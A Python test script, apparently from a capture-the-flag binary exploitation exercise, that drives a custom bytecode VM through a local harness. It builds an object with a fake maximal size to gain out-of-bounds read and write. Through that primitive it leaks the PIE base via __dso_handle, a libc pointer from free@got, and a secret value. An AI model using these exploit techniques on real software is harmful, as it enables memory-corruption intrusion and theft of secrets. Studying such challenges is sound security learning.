import sys
sys.path.insert(0, "/tmp/ob")
from obasm import Program, DATA0, HEADER_BASE, STRIDE, SECRET_ADDR, DSO_HANDLE, FREE_GOT, offset_for_pie_addr
from harness import Local

def run_test(label, prog, action):
    h = Local()
    try:
        h.send_program(prog.buf)
        banner = h.banner()
        print(label, "banner:", banner)
        action(h)
    except Exception as e:
        print(label, "EXCEPTION:", repr(e))
    finally:
        tail = h.drain(0.5)
        err = h.stderr_drain(0.3)
        if tail:
            print(label, "tail stdout:", tail)
        if err:
            print(label, "stderr:", err)
        h.close()

# Test 1: trivial halt
p = Program()
p.halt()
run_test("T1-halt", p, lambda h: None)

# Test 2: LDIMM + OUT roundtrip
p = Program()
p.ldimm(0, 0x1122334455667788)
p.out(0)
p.halt()
def act2(h):
    v = h.out_u64()
    print("T2 got:", hex(v))
run_test("T2-ldimm-out", p, act2)

# Test 3: create inline object idx=0 with huge fake size, write qword at offset 0, read it back
p = Program()
p.ldimm(1, 0xFFFFFFFFFFFFFFFF)   # reg1 = fake size
p.obj(0, 1)                       # obj idx0, size=reg1
p.ldimm(2, 0)                     # reg2 = offset 0
p.ldimm(3, 0xDEADBEEFCAFEBABE)    # reg3 = value to write
p.wr(0, 2, 3)                     # WR(idx0, offreg=reg2, valreg=reg3)
p.rd(4, 0, 2)                     # RD(dest=reg4, idx0, offreg=reg2)
p.out(4)
p.halt()
def act3(h):
    v = h.out_u64()
    print("T3 got:", hex(v), "expect 0xdeadbeefcafebabe")
run_test("T3-wr-rd", p, act3)

# Test 4: leak __dso_handle self pointer (pie_base + 0x4008) and free@got (libc pointer)
p = Program()
p.ldimm(1, 0xFFFFFFFFFFFFFFFF)
p.obj(0, 1)
off_dso = offset_for_pie_addr(DSO_HANDLE, 0)
p.ldimm(2, off_dso)
p.rd(5, 0, 2)
p.out(5)
off_free = offset_for_pie_addr(FREE_GOT, 0)
p.ldimm(2, off_free)
p.rd(6, 0, 2)
p.out(6)
off_secret = offset_for_pie_addr(SECRET_ADDR, 0)
p.ldimm(2, off_secret)
p.rd(7, 0, 2)
p.out(7)
p.halt()
def act4(h):
    dso = h.out_u64()
    free_leak = h.out_u64()
    secret = h.out_u64()
    print("T4 dso_handle value:", hex(dso))
    print("T4 free@got leak (libc ptr):", hex(free_leak))
    print("T4 secret:", hex(secret))
run_test("T4-leak", p, act4)
